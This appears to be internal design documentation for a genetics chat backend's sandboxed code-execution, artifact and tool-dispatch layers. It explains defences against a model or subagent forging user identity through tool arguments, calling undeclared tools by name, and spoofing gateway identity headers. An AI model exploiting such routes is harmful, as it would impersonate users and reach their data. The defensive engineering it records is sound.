| `run_analysis` | Run one Python script in the sandbox and return what it printed. Takes `code`, an optional `timeout_s` (1–120, default 60) and an optional `inputs` list (at most `sandbox_client.MAX_INPUTS` items, each naming exactly one source — a `url` fetched through url-fetcher, or the `attachment_id` of a file the user uploaded to this session — with an optional `name`; resolved to bytes before any credential is minted, and the names they were delivered under come back in the result for `genetics.open_input`) — **and no identity**: the authenticated user and the chat session id are injected by the caller — `llm_service._execute_tool` on the main path, `subagent._execute_subagent_tool` on the subagent path — each stripping any same-named key the model emitted first. Image artifacts the script writes are fetched and shown to the user automatically (see below); every other artifact is listed and can be read back by name with `read_artifact` within the sandbox's 300-second retention window. Chat-backend only; not registered on the MCP server at all |
| `list_capabilities` | SDK catalogue, one module at a time (the `module` enum in `tools/definitions.py`); omit the argument for an index of module names and their exports. `plots` is the standard-figure surface — functions that draw rather than fetch — `linemodels` the line-model fits, `mr` Mendelian randomization and `enrichment` the gene set analyses; each one's members come from its module's `__all__`, which is also what the shipped stub is generated from and gated against. **Every** response carries a `usage` line with the exact import statement — the only reachable statement of it, since the catalogue strips module docstrings and `sdk.__doc__` is where the line otherwise lives (`genetics-results-suite-706`) — and, for a named module, the call path written against one of that module's real exports, because the import line alone reads as `genetics.<name>(...)` and that is right for exactly one of them. Signatures and docstrings are rendered from the live SDK objects with `inspect`, not from a checked-in copy, so a new dataset function appears without a doc edit and cannot drift. This is what makes the catalogue cost zero per-turn context: the model carries one tool description instead of a signature per data product |
| `read_artifact` | Read one artifact **of a `run_analysis` run in this chat session**, proxied over the sandbox's `GET /artifact` (`genetics-results-suite-4h6.52`). Takes a bare artifact **name** — never a path, never an execution id, which chat-backend resolves server-side against the executions it recorded for the authenticated **`(sub, session_id)`** pair (`genetics-results-suite-dh3` — `session_id` alone is client-supplied and authorizes nothing); another user's or another session's name is `404`, indistinguishable from one that never existed. Text is returned inline (100k chars, `truncated` flag), binary base64-encoded with its content type; over the transport's 512 KiB cap is refused rather than cut, because a truncated PNG is garbage rather than a short answer. Readable for `RETENTION_S` (300 s) after the run. Chat-backend only — excluded from MCP server |

**All three live in `CODE_EXECUTION_TOOL_DEFINITIONS`**, the list `resolve_tools` includes
on the code surface and no other; they hand work to another runtime rather than fetching
data, which is what `launch_subagents` is. Living in that list excludes nothing from a
subagent — a skill narrows by name from the whole local set — so `subagent.py` names the
tools a subagent may not have explicitly:
`disabled |= {"launch_subagents", "read_artifact", "list_capabilities"}`. That name list is what keeps a subagent from launching subagents of
its own or reaching another execution's artifacts; `tests/test_subagent.py` pins it.

`run_analysis` is deliberately **not** in that set. It was, while `run_subagents` took no
identity at all and a subagent that named the tool would have reached
`mint_execution_tokens` under a `user` of its own invention. `run_subagents` now takes the
caller's authenticated `(user, session_id)` and its provenance flag as keyword-only
arguments, threaded from the request context through `_run_subagent` to
`_execute_subagent_tool`, which strips and replaces the same three keys the main path does.
So the credential a subagent's execution is minted against has the same subject as the
request that launched it, and `tasks` — written by a model — cannot influence it. One skill
declares the tool (`data_analysis`); the dispatch allow-list below is what keeps the other
four from naming it.

**Dropping a tool from the list only stops it being offered — the dispatcher is what
enforces it.** `subagent.py:_execute_subagent_tool` used to resolve the model's
`tool_name` against the executor with `getattr`, so any executor attribute could be
called by naming it, whether or not the skill declared it — and a subagent's task text is
written by the main agent, which *does* have `run_analysis`. It now refuses (and logs at
`WARNING`) any `tool_name` absent from the set `_get_tool_definitions(skill)` produced for
that skill, which covers the local, sandbox and external branches at once. Without it the
`run_analysis` handler was reachable with a model-supplied `user`/`session_id`, which
`mint_execution_tokens` would have made the `sub`/`sid` of both per-execution JWTs and of
every audit record — the forgery the `llm_service` strip exists to prevent, on the same
tool. Now that one skill does declare `run_analysis`, this guard is the whole of what keeps
the other four skills off it, and the identity strip runs on the dispatch that follows.
`tests/test_subagent.py::TestSubagentDispatchAllowList` pins the refusal, the by-name case,
that a declared tool still dispatches, and that a model-supplied `user` on a *declared*
`run_analysis` is replaced by the caller's rather than honoured.

#### What `run_analysis` returns, and why it is rendered rather than forwarded

`sandbox_client.execute` returns the supervisor's 200 body **unchanged**; the handler
rebuilds it field by field into `success` / `status` / `output` / `output_truncated` /
`artifacts` / `artifacts_note`, and on a non-`ok` status adds `error`, `error_type`,
`traceback`, `limit_exceeded` and a `hint`. Four fields are rendered **only when they say
something**: `duration_ms` when the supervisor reported one, `artifacts_omitted` when it is
greater than zero, `artifacts_retained_in_clear` (plus the note that goes with it) when
it is `true`, and `artifacts_not_delivered` when the automatic fetch left something behind —
each entry names the artifact and why (over the per-artifact read cap, past the per-run
count of images or files, or unservable), and `artifacts_note` names the images that were
shown so the model cannot describe one that was not. Like the clear-text flag it is placed
before `output`, so a result truncated to a prefix still carries it. Two reasons for the rebuild, and neither is that the contract's field set is
closed — it is not, an unknown `status` renders as itself and counts as not-ok, and an
unrecognised `error.type` is a label to display rather than something switched on:

- **`execution_id` must not reach the model.** It is the join key for the audit trail and
  for the manifest chat-backend records against the `jti`/`sid`; putting it in context
  invites a model-*supplied* one back in, which is what artifact resolution rules out.
- **A manifest entry is `name`/`size`/`content_type` and nothing else** — no path, no id,
  no URL — so entries are rebuilt to that shape and malformed ones dropped.

The failure half is deliberately as detailed as the success half: a failing script costs a
full model roundtrip, and the epic's measurements put a third of all spend in the tail of
turns with 6+ roundtrips. So the error carries the exception type, the traceback tail, and
which limit fired, plus a hint that points at `list_capabilities` when the type suggests
the SDK was called differently from how it is defined.

**Image artifacts come back automatically; nothing else comes back at all, and every tool
description says so.** After a `status: ok` run, `_fetch_analysis_images` reads the manifest,
takes up to four entries whose `content_type` starts with `image/` and whose listed size is
under the sandbox's 512 KiB per-read cap, and fetches each over the supervisor's
`GET /artifact` route (`genetics-results-suite-8z1`; contract in
`genetics-results-suite/docs/code-execution-security.md` §2). They ride on the result under
`images`, and `_stream_anthropic` streams each as an `image` chunk and **strips the key
before the dict is serialised into the `tool_result`** — base64 in context is tokens paid for
something the model cannot see. The `execution_id` used for the fetch comes from the
supervisor's own echoed response and is still kept out of everything the model reads.

Every **other** artifact is read back by name with `read_artifact`, which
`genetics-results-suite-4h6.52` turned into a proxy over the same route. Both readers now go
through one client method, `SandboxClient.get_artifact`, so the 512 KiB cap and the decode are
stated once; before that the tool read a local directory in this process that was never the
sandbox's `/scratch`, and the two disagreed on the cap. `read_artifact`'s **byte** ceiling
therefore dropped from 4 MiB to the transport's 512 KiB — a reduction, and the honest one,
because the supervisor answers `413` above its own cap. The 100k-character **text**
truncation survived the move: it bounds the model's context, which no transport cap does.

**The name is resolved server-side against the authenticated USER AND session, and nothing
else is addressable.** `run_analysis` records each completed execution's manifest in
`_ArtifactManifests` (`tools/orchestration.py`) under the key **`(sub, sid)`**;
`llm_service._execute_tool` injects that pair into `read_artifact` exactly as it injects the
identity into `run_analysis`, stripping any same-named key the model emitted, and the declared
schema still has exactly one parameter, `name`. **The user term is what makes the key an
authorization** (`genetics-results-suite-dh3`): `session_id` arrives in the `/v1/chat` body and
nothing validates it against the caller, so keying on it alone let one user put another's
session id in their own request and read that user's artifacts; `sub` is server-derived
(`get_authenticated_user`), so a stolen or guessed
`sid` now resolves to nothing for anyone but its owner. **Both tools carry the gateway-asserted
gate** (`genetics-results-suite-4h6.84`), and that is what the user term rests on:
`get_authenticated_user` honours the proxy identity header from any holder of
`INTERNAL_API_SECRET`, so a read path without the gate would have made `sub` exactly as
forgeable as `sid` — `read_artifact` gained the same gate, with the same refusal, under `dh3`. A name recorded under another user or
another session resolves to nothing and returns the **same** "not found" as a name that never
existed, and both halves **fail closed**: a call missing either `user` or `session_id` reads
nothing rather than falling back to the half it has, and a record missing either stores
nothing. Within one key a collision resolves to the most recently completed execution that
produced the name. The map is **in memory, bounded (512 `(sub, sid)` keys × 128 executions) and
expires at the supervisor's
300-second `RETENTION_S`** — persisting it would outlive both the artifacts and the
supervisor-memory key that decrypts them, promising reads that can only come back `404` or
`409`. `409 ArtifactModified` (a same-uid peer altered the file during retention) is surfaced
as its own non-retryable error telling the model to re-run rather than re-read; `413` tells it
to write a smaller file.

**The SDK is importable as `genetics`, which is what everything already called it.** The
package is `genetics_mcp_server.sdk`; the sandbox image installs a `sys.modules` alias
(`sandbox/genetics_alias.py` in genetics-results-suite) so `import genetics` resolves to
the same object — not a copy, which would give `configure()` two pieces of client state.
Before that, every tool description, the `list_capabilities` module enum, the shipped
`genetics.pyi` stub and the schema README all said `genetics` while only
`genetics_mcp_server.sdk` imported, and the one place the true line lived — `sdk.__doc__` —
is deliberately stripped from the catalogue. Nothing reachable from inside an execution
stated it, so every measured session opened with `import genetics` → `ModuleNotFoundError`,
a second wrong guess and three `pkgutil` probes: six executions before any real work
(`genetics-results-suite-706`). The catalogue now also returns the import line on every
response, so the fix does not depend on the image alone.

**`run_analysis` is the one tool that fails closed without a chat session, and a client
must have one before it sends the turn.** The executor refuses a call with no `user` or no
`session_id` — `SandboxNotConfigured`, `retryable: False` — because those two become the
`sub`/`sid` of the per-execution JWTs and so of every audit record, the artifact retention
scope and the per-`jti` budgets. There is no placeholder that would be honest. The failure
is a **wiring** fault, not a script fault, and is logged at `ERROR` as
`run_analysis called without an authenticated identity (user=… session=…)` with the two
booleans, precisely so an operator can tell which half is missing.

**An authenticated caller is not enough — the dispatch requires a real person.** The
executor also refuses a `run_analysis` whose `user` is the `mcp-tool` service identity
(`auth.core.SERVICE_IDENTITY`), with the same `SandboxNotConfigured` / `retryable: false`
shape and an `ERROR` log line. This is the MCP-exclusion boundary, and it is one hop
longer than the network layer covers (`genetics-results-suite-4h6.27`): the NetworkPolicy
closes mcp-server → sandbox, but mcp-server holds `INTERNAL_API_SECRET` and is admitted to
chat-backend:8000, and a valid marker with no identity header resolves to exactly that one
service string (`genetics-results-suite-th2`) — so mcp-server → chat-backend → sandbox was
open. The check sits at the **tool dispatch**, not on the HTTP route, because that is the
narrow waist every execution passes (streaming chat, subagent dispatch, anything added
later) and because it sits immediately before `mint_execution_tokens`, so no credential
can be minted for a subject that was refused. A
route-level check would guard only the routes someone remembered to decorate, and would
also refuse plain chat, which the marker identity may legitimately use.

**And the dispatch requires a secret only auth-gateway holds, not merely a marker**
(`genetics-results-suite-4h6.84`). The guard above catches the marker-*alone* caller, i.e.
`auth_required`'s case 3. Case 1 beats case 3: an identity header, once present, decides the
outcome, so any holder of `INTERNAL_API_SECRET` could send
`X-Goog-Authenticated-User-Email: someone@finngen.fi` alongside the marker, resolve to that
address rather than to `mcp-tool`, and have both per-execution JWTs minted with `sub` set to
the address it typed — `session_id` being client-supplied, the artifact scope and the audit
trail would then name a person who never asked. `run_analysis` therefore takes a keyword-only
`gateway_asserted`, defaulting **False** so that a caller which states no provenance is refused
rather than trusted, and refuses with the same `SandboxNotConfigured` / `retryable: false`
shape when it is not set. `auth/dependencies.py:gateway_asserted_identity` computes it from
the request — `X-Gateway-Auth: $GATEWAY_IDENTITY_SECRET` **and** an identity header, the pair
that only a verified browser session produces — and `POST /chat/v1/chat` plumbs it through
`stream_chat` → `_stream_anthropic` → `_execute_tool`, where it is injected alongside the
authenticated `user`/`session_id` and stripped from the model's input for the same reason they
are. `GATEWAY_IDENTITY_SECRET` is a **distinct secret** from `INTERNAL_API_SECRET`
(`gateway-identity-secret` in `genetics-secrets`), mounted into auth-gateway and chat-backend
only; `auth/core.py:is_gateway_caller` compares it constant-time and answers **False** whenever
it is unset, so a deployment that never provisioned it refuses code execution rather than
admitting everyone. The first version of this gate keyed on the *transport* — the marker
arriving in `X-Internal-Auth` rather than `Authorization: Bearer` — and was measurably
bypassable, because mcp-server and results-api hold `INTERNAL_API_SECRET` by design and pick
their own header names; a header name is not a secret. Bound, so it is not read as more than it
is: a compromised auth-gateway, or a leak of `GATEWAY_IDENTITY_SECRET` to any pod that can
reach chat-backend:8000, still reaches this dispatch, and it is gated on `REQUIRE_AUTH` exactly
as `auth_required`'s first branch is — under `REQUIRE_AUTH=false` there is no proxy to assert
anything and it stands down with the rest of authentication. The suite spec's
`docs/code-execution-security.md` §5 "Layer 2c" owns the cross-repo statement.

That made the browser's lazy session creation a bug rather than a preference
(`genetics-results-suite-vda`): a chat started by typing created its session *after* the
exchange, so the first turn arrived with `session_id: null` and could not run code, while
every other tool worked and hid it. The client now resolves the session before the request
(`LLMChat`'s `onEnsureSession`). Any other surface embedding the chat needs the same — a
session id, or a client-minted conversation id as secret chats use.

**The tool-use indicator mirrors the identity strip; the length cap is a log concern
only.** The `tool_use` chunk and its log line are rendered from the raw `tool_use.input`,
one layer above the strip in `_execute_tool`, so a model-invented `user` would be logged
and streamed as if it were a real argument even though it never reaches the handler — and
in a log join that reads as identity. `_stream_anthropic` drops `user`/`session_id` from
the displayed input for `run_analysis` (the authenticated pair is already on every line
via `log_prefix`). `_loggable_tool_input` cuts `code` to `_LOG_CODE_CHARS` (400) with a
total-length marker so a 256 KiB script does not land in one log line.

The **stream** carries the input whole (`genetics-results-suite-inp`). Until then the tool
call reached the client as markdown prose — `*[Using tool: name; code: …]*` — truncated to
the same 400 chars, which meant the field the user most needed to read was the one field
guaranteed to be cut off, with nothing to expand. It is now a structured `tool_use` SSE
event the client renders as a collapsed disclosure. Stored history still holds the prose
markers for every turn predating the change; `_TOOL_USE_MARKER_RE` matches both those and
the client-written `[TOOLUSE:<base64>]` marker that replaced them, so neither shape reaches
the model on replay.

**The turn budget is this layer's, not the transport's** (`ServerToolExecutor._RUN_ANALYSIS_DEADLINE_S`,
300 s, applied with `asyncio.wait_for`). `sandbox_client` bounds each *attempt* correctly
and deliberately offers no total, because its per-attempt read deadline is derived from the
supervisor's own worst-case hold time (120 s queued + `timeout_s` + 15 s margin). The
attempts sum, though: 5 + 10 + 255, a 60 s `Retry-After`, then another 270 is ~585 s, and
ten minutes inside one tool call is not a chat turn. 300 s is the smallest cap that never
truncates a legitimate single attempt (270 s at the maximum `timeout_s`), so raising
`timeout_s` trades away the retry rather than the run. Exceeding it reports
`TurnBudgetExceeded` and says the script may still be running — a shape the benchmark
buckets on its own, since it is neither cleanly a script failure nor cleanly an
infrastructure fault (a single script cannot reach a 300 s cap against a 120 s
`MAX_TIMEOUT_S`). `SandboxUnavailable` is unambiguously infrastructure: a deploy left no
sandbox for up to ~130 s (`strategy: Recreate` plus `terminationGracePeriodSeconds: 130`).
`SandboxRejected` and the blank-script `EmptyScript`, by contrast, are the model's own
doing — it chose the `timeout_s`, the code size or the empty string.

**`SandboxTokenUnavailable` is caught first and by name, and `run_analysis` has no
`except Exception` at all** — a deliberate departure from the ~40 handlers around it.
`mint_execution_tokens` raises it (a plain `RuntimeError`) when `SANDBOX_TOKEN_SIGNING_KEY`
is unset. The house style would catch it and hand the model an ordinary "tool failed";
that is not a security hole, since the client raises before any request and no credential
is ever sent, but it turns an operator-visible misconfiguration into a model-visible
failure the model then retries against a sandbox that can never work. It is reported as
`SandboxNotConfigured` with `retryable: False`, and `tests/test_code_execution_tools.py`
pins both the behaviour and — by parsing the handler's AST — the clause ordering.

**`SandboxNotConfigured` is handled once, at the transport rather than per caller.**
`_sandbox` is a `cached_property` whose constructor raises when `SANDBOX_URL` is unset, so
"nothing is configured" would otherwise surface as a bare exception at any attribute access
— and `read_artifact` touches it in no `try` of its own. Both entry points resolve through
`ServerToolExecutor._sandbox_or_operator_error`, which returns the same `SandboxNotConfigured` /
`retryable: False` shape either way, so a new caller fails in the house style without having
to remember a handler and there is no clause ordering to get wrong.

**Exposure decision**: `run_analysis` and `read_artifact` are in the `_mcp_disabled`
literal in `mcp_server.py`. This is a security control, not a product decision — the user
requires that code execution is not reachable via MCP. `run_analysis` additionally has
**no `register_mcp_tools` block at all**, which is a second registration-layer control
that no configuration can undo, since `disabled_tools` can only subtract: the entry in
`_mcp_disabled` is the half an env-driven `disabled_tools` and a future refactor can
disturb, and it is what would catch a block added later. Both are asserted against the
*registered tool list* rather than against the constant. Every handler in
`register_mcp_tools` is registered through one gate (`_gate`), so a name in `disabled_tools`
is withheld wherever it appears rather than only where someone remembered to write a guard
around it — previously most handlers registered unconditionally, which made naming a data
tool in the set inert. The gate takes an optional `code_execution` surface that subtracts by
the same rule `resolve_tools` uses; the deployed server passes none, so /mcp is still every
handler minus `_mcp_disabled`. It can only ever subtract, which is what the missing
`run_analysis` handler survives: selecting the code surface names `run_analysis` and still
registers nothing.
`list_capabilities` is deliberately **not** excluded: what it renders is per-function SDK
signatures and docstrings, which describe the SDK's shape rather than data, session state
or any execution, and an exclusion set padded with harmless names stops reading as a
security control. That surface is genuinely new disclosure to an MCP client — the SDK is
not the MCP tool surface — and is judged acceptable on its content, not on being visible
elsewhere. **Module-level** docstrings are stripped from the output for exactly that
reason: `sdk.__doc__` names the endpoint and credential env vars (`GENETICS_API_URL`,
`BIGQUERY_API_URL`, `INTERNAL_API_SECRET`) and the services behind them, none of which is
needed to write a call. The index's one-line module summaries are written in `executor.py`
(`_SDK_MODULE_SUMMARIES`) rather than sliced out of `__doc__`. What that does **not**
remove, and the justification must not pretend otherwise: function docstrings describe
the SDK, so they disclose SDK internals by **category**. The categories are the claim;
the examples are illustrative, not an enumeration (enumerating them precisely has been
attempted twice and been incomplete both times):

- the **settings mechanism** — that endpoint URLs come from the environment and cannot be
  set from a script (`_URL_SETTINGS`, `configure`);
- **internal service and component names** — `db-api`, the FinnGen LD server, the sandbox;
- the **execution model** behind an argument — e.g. that `limit=` still runs the full join
  and `ORDER BY` server-side;
- **limit and quota values** — the per-execution row cap, the per-query and per-execution
  byte quotas, and the SDK's own row ceilings.

Rewriting them is a separate decision (it would also drift the generated
`sandbox/stubs/*.pyi`). Bare `<view>` names are deliberately absent from that list: they
already appear in MCP tool descriptions, so they are not new disclosure. The dataset
holding them is never named anywhere this server emits — SQL leaves here unqualified and
db-api resolves it against its own `DATASET_ID` — so there is nothing to disclose.

**Where the artifact read happens**: **inside the sandbox pod, never in this process**
(`genetics-results-suite-4h6.52`). `read_artifact` issues `GET /artifact` through
`SandboxClient.get_artifact` and opens nothing locally. That is the whole point rather than an
implementation detail: this process is chat-backend, whose `/data` PVC holds `chat_history.db`
and `llm_config.db`, and the obvious allow-list an implementer reaches for —
`SUBAGENT_ALLOWED_PATHS` — is exactly `/data` in the deployment. It gains no reader here, and
neither does `SANDBOX_ARTIFACTS_DIR`, whose local reader (and the `_ARTIFACTS_DIR_PREFIX`
guard around it) was removed when the proxy landed.

The structural checks did not disappear, they **moved to where the hostile party is**. The
sandbox's `read_artifact_bytes` opens `/scratch/<id>/artifacts` with
`O_RDONLY | O_DIRECTORY | O_NOFOLLOW`, opens the artifact as a bare name **relative to that
fd** with `O_NOFOLLOW | O_NONBLOCK`, and takes the regular-file and link-count decisions off
that one descriptor — plus two things the local reader never had: the name must appear in the
digest map the manifest was built from (so a **planted** file is a `404` before it is opened)
and the bytes must still hash to what they hashed to then (so an **altered** one is a `409`).
See `genetics-results-suite/docs/code-execution-security.md` §6.

Per read, on this side: the name check still rejects separators, `..`, NUL and absolute paths
before anything leaves the process — cheap, and it keeps a malformed name off the wire — and
the session resolution decides which execution, if any, the name belongs to. Responses map as:

| from the sandbox | tool result |
|---|---|
| `200` | `content` inline as UTF-8 (truncated at 100k chars, with `truncated: true`) or base64 with its content type |
| `404`, or a name this session never produced | `ArtifactNotFound`, not retryable — one wording for both, so probing another session discloses nothing |
| `409 ArtifactModified` | its own non-retryable error: re-run the analysis, do not re-read, and tell the user the earlier output could not be trusted |
| `413` | `ArtifactTooLarge`, not retryable: have the script write a smaller summary |
| transport failure or `500` | `ArtifactUnavailable`, **retryable** — a server-side fault, not a bad name |
| a `200` with an unparseable body (`SandboxProtocol`) | `ArtifactUnavailable`, **not** retryable: the same id and name produce the same body, so a re-ask cannot succeed |
| an `execution_id` the client's own pre-flight refused (`SandboxBadExecutionId`) | `ArtifactNotFound`, not retryable — no request was issued, and it is our wiring fault rather than the model's, so it gets the same wording as a missing name |

`retryable` means "a second ask could plausibly succeed", which only a transport-level fault
is; there is no total budget above this tool the way `run_analysis` has its 300 s `wait_for`,
so a retryable answer is retried on the model's judgement alone.

The reported `size` is the payload length. A call that arrives with no session — which nothing
does today, since the tool is excluded from MCP and from every subagent skill — is a wiring
fault and reads as "not found" rather than as a read.

#### Open Targets Platform MCP

| Tool | Description |
|------|-------------|
| `get_open_targets_graphql_schema` | Retrieve the Open Targets Platform GraphQL schema for query construction |
| `search_entities` | Search for targets, diseases, drugs, variants, and studies by name |
| `query_open_targets_graphql` | Execute GraphQL queries against the Open Targets Platform API |
| `batch_query_open_targets_graphql` | Execute the same GraphQL query with multiple variable sets |

#### MCP App views (DepMap's Data Explorer plots)

A proxied tool may carry `_meta.ui.resourceUri` (the MCP Apps extension, `io.modelcontextprotocol/ui`):
its result is meant to be drawn by an HTML view the same server serves as a `ui://` resource,
rather than read as text. DepMap's `show_data_explorer_plot` is one; its view is a
self-contained React + Plotly page that loads its points by calling `get_plot_data` back
through whoever hosts it. `mcp_proxy.py` supports exactly that shape, and nothing wider:

- **Visibility.** `_meta.ui.visibility` (default `["model", "app"]`) is honoured at both
  registration sites: a tool without `"model"` — the view's data loader — never enters the
  model's tool list, whatever the entry's `tools=` says; a tool without `"app"` is refused
  when a view calls it.
- **The result keeps its structure.** `MCPProxyClient.call_tool_raw` returns the JSON-RPC
  response whole, and `collapse_tool_response` reduces it to what `call_tool` always gave the
  model (the text content, parsed as JSON when it is). For a tool with a view,
  `execute_external_tool` attaches the CallToolResult — `content`, `structuredContent`,
  `_meta`, `isError` — under `_mcp_app`; `llm_service` lifts that out into an `mcp_app`
  stream chunk (`tool_use_id`, `tool`, `input`, `resource_uri`, `result`) before the model's
  `tool_result` is built, so the model reads the text and the browser gets the rest.
- **The browser's two routes**, both `auth_required`: `GET /chat/v1/mcp-apps/{tool}/view`
  answers `{uri, html, ui, tool}` — the view read with `resources/read` and cached per
  server and URI for `_UI_RESOURCE_TTL_S`, plus the upstream tool definition, which the
  view's SDK validates whole (`inputSchema` included) in the host context — and `POST /chat/v1/mcp-apps/{tool}/call`
  (`{name, arguments}`) relays a view's `tools/call` to the one server that serves it,
  answering the CallToolResult; 403 for a tool without `"app"` visibility, 404 for a name
  the server does not have or a host tool without a view, 502 when the server fails. They
  exist because the server sits behind the operator's OAuth login, which this process holds
  and the browser does not.
- **Persistence.** The browser embeds the `mcp_app` event in the message's `content` as
  `[MCPAPP:<base64 json>]` (`id`, `tool`, `input`, `result`), and `turns.render_transcript`
  writes the same marker when the server persists a turn, so a reopened session re-renders
  the view from the record and fetches the HTML again. `_TOOL_USE_MARKER_RE` and
  `chat_api._strip_image_markers` strip the marker from replayed assistant text.

How the browser sandboxes the view is its business (`genetics-results-browser`,
`src/features/chat/mcpApps/` and `public/mcp-app-sandbox.html`): a frame with an opaque
origin, a CSP built from what the server declared, and no route to this process but the two
above.

## Tool Profiles

## Tool surfaces

There are exactly **two** local tool surfaces, and one boolean chooses between them:
`resolve_tools(code_execution, disabled)` in `tools/definitions.py`.

Membership is one field on each tool definition, `sdk_replaceable`. The line it draws is
**internal genetics data against outside resources**, not "everything minus run_analysis": a
script inside the sandbox reaches internal data through the `genetics` SDK, and reaches
nothing else, because the sandbox egress allow-list names db-api and results-api only. So a
tool that fetches internal data is `sdk_replaceable: True` and the code surface drops it; a
tool that calls an outside host is `sdk_replaceable: False` and both surfaces carry it.
`get_myvariant_annotations` is the case that shows the field is not the panel group: it
is filed under `results` but calls myvariant.info through `external_client`.

Three tools are exempt from that rule and say so where they are defined:
`search_genes`, `search_phenotypes` and `lookup_variants_by_rsid` have SDK routes but stay on
the code surface, because resolving a symbol or a phenotype name to an id is what the model
does *before* it writes a script.

`CODE_EXECUTION_TOOL_DEFINITIONS` — `run_analysis`, `list_capabilities`, `read_artifact` — is
its own list rather than a `sdk_replaceable` value: those tools *are* code execution, so the
boolean includes them directly. `launch_subagents` reaches **neither** surface; which one
should carry it is an open question, and `ENABLE_SUBAGENTS=false` keeps it out of every
deployment meanwhile. Subagent skills are unaffected either way: each names its tools
explicitly in `skills/definitions.py` and narrows from `all_anthropic_tools()`, the whole
local set, because a skill names `run_analysis` alongside data tools and no single surface
carries both.

### The `tool_profile` edge

The chat API still takes a `tool_profile` string, and `code_execution_requested()` coerces
it to the boolean **once, where the request arrives**: **`"code"` is code execution; every
other value resolves to the no-code surface** — `None`, the retired `api`/`bigquery`/`rag`,
`nocode`, and any value this server has never heard of. That is the safe direction for a
value read back from a `chat_messages` row written by an older client.

Downstream of that edge nothing reads the name for any surface decision at all:
`resolve_local_tools`, `resolve_local_tool_names`, `get_anthropic_tools` and `stream_chat`
all take `code_execution`, `resolve_tools` takes it too, and `resolve_proxied_tools` takes
no surface argument of any kind. The string is still recorded verbatim — in the turn-metrics
row and in `stream_chat`'s tool-count log line — and `describe_available_tools` and
`/chat/v1/tools/resolved` take it only to coerce it at their own edge and, for the latter, to
report `known_profile`.

**The stored value is never rewritten.** `chat_messages.tool_profile` and
`user_settings.chat_tool_profile` keep the string the client wrote, legacy names included,
so history and the `tool_profile IS NULL` analysis still read a choice rather than a
resolution. `KNOWN_TOOL_PROFILES` survives for the two callers that must tell a recognised
value from an unrecognised one — the `DEFAULT_TOOL_PROFILE` admin validation and
`known_profile` on `/chat/v1/tools/resolved` — and for the warning's own message.

### Tool groups

Each tool has a `group` field, which is presentational: its values are the sections of the
browser's tools panel, which files each local tool under its group via `tool_group()`. **No
surface decision reads it.** The tools under each group are listed in
`genetics-results-suite/docs/chat-tool-reference.md`; the per-group totals there are generated.

| Group | Panel section | Contents |
|-------|---------------|----------|
| `lookup` | Lookup and search | Identifier resolution and the searches that are not about the hosted results: genes, phenotypes, variants, proteins, literature, the web. The code surface drops the ones marked `sdk_replaceable` like any other data tool |
| `results` | Genetics results | The hosted results themselves: credible sets, gene data, colocalization, variant annotations, etc. |
| `sql` | Database (SQL) | query_database, get_database_schema |
| `analysis` | Analysis and orchestration | launch_subagents, run_analysis, list_capabilities, read_artifact. `subagent.py` drops three of them **by name**, to prevent recursive launches and to keep a subagent away from another execution's artifacts. `run_analysis` is not dropped: the `data_analysis` skill declares it and runs under the identity the caller threads into `run_subagents` |

### Profile behavior

| `tool_profile` value | Local tools |
|----------------------|-------------|
| `"code"` | the code surface |
| `null` (default), `"api"`, `"bigquery"`, `"rag"`, `"nocode"`, any other string | the no-code surface (the last as a fallback, no error) |

**There is no external-tools column, and that is the change rather than an omission.**
`resolve_proxied_tools()` takes no argument: both surfaces are handed every proxied tool
`EXTERNAL_MCP_SERVERS` registered and every RAG tool `RAG_MCP_SERVER` registered, minus
whatever `EXTERNAL_MCP_EXCLUDE_TOOLS` removed at registration time. The externals are the
tools the sandbox cannot reach — its egress allow-list admits db-api and results-api only —
so withholding them from the code surface would leave that surface no route to them at all,
and whether the RAG group is empty is a deployment fact about `RAG_MCP_SERVER` rather than
anything a request chooses. The resolved sets themselves are frozen in
`tests/golden/tool_surface.json` — read the counts there rather than writing them here.

The fallback row is deliberate — the value is read back from `chat_messages` rows written by older clients, so an unrecognised name must not raise — but it is no longer invisible (genetics-results-suite-4h6.74). Two things report it, neither of which changes the resolution: `code_execution_requested` logs a WARNING naming the value, what it resolved to (the no-code surface) and the recognised set, the first time it sees it, **once per distinct value** (not per request — a stored bad value arrives on every turn of its session, and a per-request warning would bury itself); and `GET /chat/v1/tools/resolved?tool_profile=<value>` returns `known_profile: false` alongside the resolved `count`/`names`. The browser calls that endpoint whenever a profile is picked or restored from the user's settings and warns next to the Tools control when the answer is false.

That covers one of the two drift directions. The other is a profile added HERE that the browser predates: the browser's `ToolProfile` (`genetics-results-browser/src/features/chat/chat.types.ts`) is `"code" | "nocode"` and its coercion (`chatOptionsApi.ts`) is `value === "code" ? "code" : "nocode"` with nothing enumerated, so an unrecognised stored value narrows to `nocode` — so a user whose stored `chat_tool_profile` is a server-only name silently gets the no-code surface instead of the one they chose, and neither signal above can see it (the value never reaches this server). The browser therefore asks `/chat/v1/tools/resolved` about an unrecognised stored value too and keeps it when `known_profile` is true. Since the collapse that direction can only cost a user the `code` surface: every other value
resolves the same way whichever side invented it. Changing the accepted set here still
requires editing that file: `tests/test_unknown_profile_warning.py::test_the_profile_key_set_is_pinned_against_the_admin_default_and_the_browser` pins `KNOWN_TOOL_PROFILES` against a literal so the decision is deliberate, mirroring the browser's own pin in `useChatOptions.test.ts`.

`GET /chat/v1/tools?resolved=true[&tool_profile=<value>][&enable_tools=false]` answers this table for a caller: a list of `{name, description, group, source}`, where `source` is `local`, `external` or `rag` and `group` is null for the two proxied sources. Bare (`resolved` omitted) the endpoint keeps its older answer — `TOOL_DEFINITIONS` verbatim, with each tool's full `parameters`, but no profile filter, no `disabled_tools`, and neither the BigQuery nor the subagent list — which is the raw catalogue, not a surface anyone is ever handed. The browser's Tools panel (`genetics-results-browser/src/features/chat/ToolsDialog.tsx`) shows a user what the assistant on screen can do, so it asks with `resolved=true` and the conversation's own profile. Both halves resolve through the same functions a chat request does — `LLMService.resolve_local_tools` and `resolve_proxied_tools`, the latter extracted from `stream_chat` for exactly this reason — so the panel cannot name a tool the model was not given, or miss one it was.

The two proxied sources that endpoint reports — the external servers (gnomAD, Open Targets from `EXTERNAL_MCP_SERVERS`) and the RAG server (`RAG_MCP_SERVER`) — are the same for every profile value, so a `source` of `external` or `rag` tells a caller where a tool came from and never which profile earned it.

